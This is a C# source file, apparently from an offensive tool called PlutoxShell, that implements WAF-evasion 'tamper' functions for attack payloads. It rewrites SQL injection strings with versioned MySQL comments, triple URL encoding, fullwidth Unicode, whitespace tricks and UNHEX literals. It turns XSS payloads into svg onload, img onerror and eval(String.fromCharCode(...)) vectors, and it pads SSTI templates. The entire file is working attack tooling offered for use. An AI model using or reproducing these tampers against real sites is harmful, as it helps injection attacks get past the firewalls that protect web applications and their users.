using System.Globalization;
using System.Text;
using System.Text.RegularExpressions;

namespace PlutoxShell.Builtin.Native.Features.Waf;

public static partial class WafTampers
{
    private static string SqlCommentFragment(string payload, IReadOnlyDictionary<string, string> options)
    {
        if (payload.Length == 0) return payload;
        string[] comments = ["/**/", "/***/", "/*!*/", "/*!50000*/", "/*!union*/", "/*!select*/", "/**_**/", "/*%/", "/**__*/"];
        var output = new StringBuilder(payload.Length);
        foreach (var character in payload)
        {
            output.Append(character);
            if (character == ' ' || character is '\'' or '"' && Random.Shared.NextDouble() > 0.7) output.Append(comments[Random.Shared.Next(comments.Length)]);
        }
        return output.ToString();
    }

    private static string SqlNumericBypass(string payload, IReadOnlyDictionary<string, string> options) => payload
        .Replace("'", "\"", StringComparison.Ordinal)
        .Replace("1=1", "2>1", StringComparison.Ordinal)
        .Replace("1=2", "2>3", StringComparison.Ordinal)
        .Replace("=", " LIKE ", StringComparison.Ordinal)
        .Replace("OR", "||", StringComparison.Ordinal)
        .Replace("AND", "&&", StringComparison.Ordinal);

    private static string SqlParenWrap(string payload, IReadOnlyDictionary<string, string> options)
    {
        var result = RxReplace(payload, @"\b(or|and)\s+(\d+)\s*=\s*(\d+)", match => $"{match.Groups[1].Value}({match.Groups[2].Value}={match.Groups[3].Value})");
        return RxReplace(result, @"\b(or|and)\s+('[^']*')\s*=\s*('[^']*')", match => $"{match.Groups[1].Value}({match.Groups[2].Value}={match.Groups[3].Value})");
    }

    private static string SqlVersionedKeywords(string payload, IReadOnlyDictionary<string, string> options) => payload.Length == 0 ? payload :
        RxReplace(payload, @"\b(UNION|SELECT|FROM|WHERE|AND|OR|ORDER|GROUP|HAVING|INSERT|UPDATE|DELETE)\b", match => "/*!50000" + match.Value.ToUpperInvariant() + "*/");

    private static string SstiObfuscation(string payload, IReadOnlyDictionary<string, string> options)
    {
        if (payload.Length == 0) return payload;
        var strategy = OptionInt(options, "strategy", -1);
        if (strategy == -1) strategy = Random.Shared.Next(3);
        if (strategy == 0) return payload.Replace("{{", "{{ ", StringComparison.Ordinal).Replace("}}", " }}", StringComparison.Ordinal).Replace("{%", "{% ", StringComparison.Ordinal).Replace("%}", " %}", StringComparison.Ordinal);
        if (strategy == 1) return payload.Replace("*", " * ", StringComparison.Ordinal).Replace("+", " + ", StringComparison.Ordinal).Replace("-", " - ", StringComparison.Ordinal).Replace("=", " = ", StringComparison.Ordinal);
        return payload.Replace("{{", "{{\n", StringComparison.Ordinal).Replace("}}", "\n}}", StringComparison.Ordinal).Replace("{%", "{%\n", StringComparison.Ordinal).Replace("%}", "\n%}", StringComparison.Ordinal);
    }

    private static string TabifySpaceCommon(string payload, IReadOnlyDictionary<string, string> options) => payload.Replace(" ", "\\t", StringComparison.Ordinal);
    private static string TabifySpaceUncommon(string payload, IReadOnlyDictionary<string, string> options) => payload.Replace(" ", "        ", StringComparison.Ordinal);

    private static string TripleUrlEncode(string payload, IReadOnlyDictionary<string, string> options)
    {
        var output = new StringBuilder(payload.Length);
        foreach (var character in payload)
        {
            if (!AsciiPunctuation(character) && character != ' ') output.Append(character);
            else if (character == '_') output.Append(Quote("%255F", plus: true));
            else if (character == '.') output.Append(Quote("%252E", plus: true));
            else output.Append(Quote(Quote(Quote(character.ToString(), plus: true), plus: true), plus: true));
        }
        return output.ToString();
    }

    private static string UnhexConcat(string payload, IReadOnlyDictionary<string, string> options) => EncodeSqlLiterals(payload, content => "UNHEX('" + HexBytes(content) + "')");

    private static string UnicodeEscape(string payload, IReadOnlyDictionary<string, string> options) => payload.Length == 0 ? payload :
        RxReplace(payload, "['\"<>=/()\\\\\\s]", match => "\\u" + ((int)match.Value[0]).ToString("x4", CultureInfo.InvariantCulture), false);

    private static string UnicodeFullwidth(string payload, IReadOnlyDictionary<string, string> options)
    {
        if (payload.Length == 0) return payload;
        var parts = Regex.Split(payload, @"(%[0-9A-Fa-f]{2}|\\x[0-9A-Fa-f]{2}|\\u[0-9A-Fa-f]{4}|0x[0-9A-Fa-f]+)", RegexOptions.CultureInvariant, RegexTimeout);
        var output = new StringBuilder(payload.Length);
        for (var index = 0; index < parts.Length; index++)
        {
            if (index % 2 == 1) output.Append(parts[index]);
            else foreach (var character in parts[index]) output.Append(character is >= '!' and <= '~' ? (char)(character + 0xFEE0) : character);
        }
        return output.ToString();
    }

    private static string UnicodeNormalize(string payload, IReadOnlyDictionary<string, string> options)
    {
        var output = new StringBuilder(payload.Length);
        foreach (var character in payload)
        {
            if (character == ' ') output.Append('\u3000');
            else if (character is >= '!' and <= '~') output.Append((char)(character + 0xFEE0));
            else output.Append(character);
        }
        return output.ToString();
    }

    private static string Uppercase(string payload, IReadOnlyDictionary<string, string> options) => payload.ToUpperInvariant();
    private static string UrlEncode(string payload, IReadOnlyDictionary<string, string> options) => string.Concat(payload.Select(character => AsciiPunctuation(character) ? "%" + ((int)character).ToString(CultureInfo.InvariantCulture) : character.ToString()));
    private static string UrlEncodeAll(string payload, IReadOnlyDictionary<string, string> options) => string.Concat(payload.EnumerateRunes().Select(rune => "%" + rune.Value.ToString(CultureInfo.InvariantCulture)));

    private static string WhitespaceVariation(string payload, IReadOnlyDictionary<string, string> options)
    {
        string[] variants = ["/**/", "%09", "%0a", "%0d", "%0b", "%0c", "%00", "\t", "\n", "\r", "\v", "\f", "/*!*/", "/**_**/", "/*!50000*/"];
        return string.Concat(payload.Select(character => character == ' ' ? variants[Random.Shared.Next(variants.Length)] : character.ToString()));
    }

    private static string XmlEncoding(string payload, IReadOnlyDictionary<string, string> options) => "<?xml version=\"1.0\" encoding=\"UTF-8\"?><query>" + payload + "</query>";

    private static string XssAttributeInjection(string payload, IReadOnlyDictionary<string, string> options)
    {
        if (payload.Length == 0) return payload;
        string[] whitespace = ["\t", "\n", "\r", "\f"];
        var selected = whitespace[Random.Shared.Next(whitespace.Length)];
        var insertion = string.Concat(Enumerable.Repeat(selected, Random.Shared.Next(1, 3)));
        var result = RxReplace(payload, "<([a-zA-Z][a-zA-Z0-9]*)", match => match.Value + insertion, false);
        return RxReplace(result, @"\b(on[a-z]+)(\s*=)", match => insertion + match.Groups[1].Value + match.Groups[2].Value, false);
    }

    private static string XssEventHandler(string payload, IReadOnlyDictionary<string, string> options)
    {
        const string script = "<script[^>]*>(.*?)</script>";
        var match = Regex.Match(payload, script, RegexOptions.IgnoreCase | RegexOptions.Singleline | RegexOptions.CultureInvariant, RegexTimeout);
        var javascript = match.Success && !string.IsNullOrWhiteSpace(match.Groups[1].Value) ? match.Groups[1].Value.Trim() : "alert(1)";
        string[] variants = ["<svg onload={js}>", "<img src=x onerror={js}>", "<body onload={js}>", "<details open ontoggle={js}>", "<audio src=x onerror={js}>", "<marquee onstart={js}>"];
        var variant = OptionInt(options, "variant", 0);
        var replacement = variants[((variant % variants.Length) + variants.Length) % variants.Length].Replace("{js}", javascript, StringComparison.Ordinal);
        var result = Regex.Replace(payload, script, _ => replacement, RegexOptions.IgnoreCase | RegexOptions.Singleline | RegexOptions.CultureInvariant, RegexTimeout);
        if (result.Contains("<script", StringComparison.OrdinalIgnoreCase))
            result = Regex.Replace(result, "<script[^>]*>.*", _ => replacement, RegexOptions.IgnoreCase | RegexOptions.Singleline | RegexOptions.CultureInvariant, RegexTimeout);
        return result;
    }

    private static string XssJavascriptObfuscation(string payload, IReadOnlyDictionary<string, string> options)
    {
        if (payload.Length == 0) return payload;
        var strategy = OptionInt(options, "strategy", -1);
        if (strategy == -1) strategy = Random.Shared.Next(3);
        if (strategy == 0)
        {
            string[] keywords = ["if", "else", "for", "while", "do", "switch", "case", "default", "function", "return", "var", "let", "const", "new", "typeof", "in", "of", "delete", "void", "this", "true", "false", "null", "undefined"];
            return RxReplace(payload, @"\b([A-Za-z_$][\w$]*)\s*(?=\()", match =>
            {
                var word = match.Groups[1].Value;
                return keywords.Contains(word.ToLowerInvariant()) ? word : string.Concat(word.Select(character => "\\x" + ((int)character).ToString("x2", CultureInfo.InvariantCulture)));
            }, false);
        }
        if (strategy == 1) return RxReplace(payload, @"\b[A-Za-z_$][\w$]*\([^()]*\)", match =>
            "eval(String.fromCharCode(" + string.Join(",", match.Value.EnumerateRunes().Select(rune => rune.Value.ToString(CultureInfo.InvariantCulture))) + "))", false);
        return RxReplace(payload, @"(\([^()]*\))", match => match.Value.Replace("(", "(\n", StringComparison.Ordinal).Replace(")", "\n)", StringComparison.Ordinal), false);
    }

    private static string XssVectorVariation(string payload, IReadOnlyDictionary<string, string> options)
    {
        if (payload.Length == 0) return payload;
        (string Open, string Close)[] variants = [("<script>", "</script>"), ("<img src=x onerror=", ">"), ("<svg onload=", ">"), ("<body onload=", ">")];
        var selected = variants[Random.Shared.Next(variants.Length)];
        var result = payload.Replace("<script>", selected.Open, StringComparison.Ordinal).Replace("</script>", selected.Close, StringComparison.Ordinal);
        // Python 源中的 '\u0061lert' 解析后仍为 alert，因此该替换不改变文本。
        return result.Replace("(", "&#40;", StringComparison.Ordinal).Replace(")", "&#41;", StringComparison.Ordinal);
    }
}
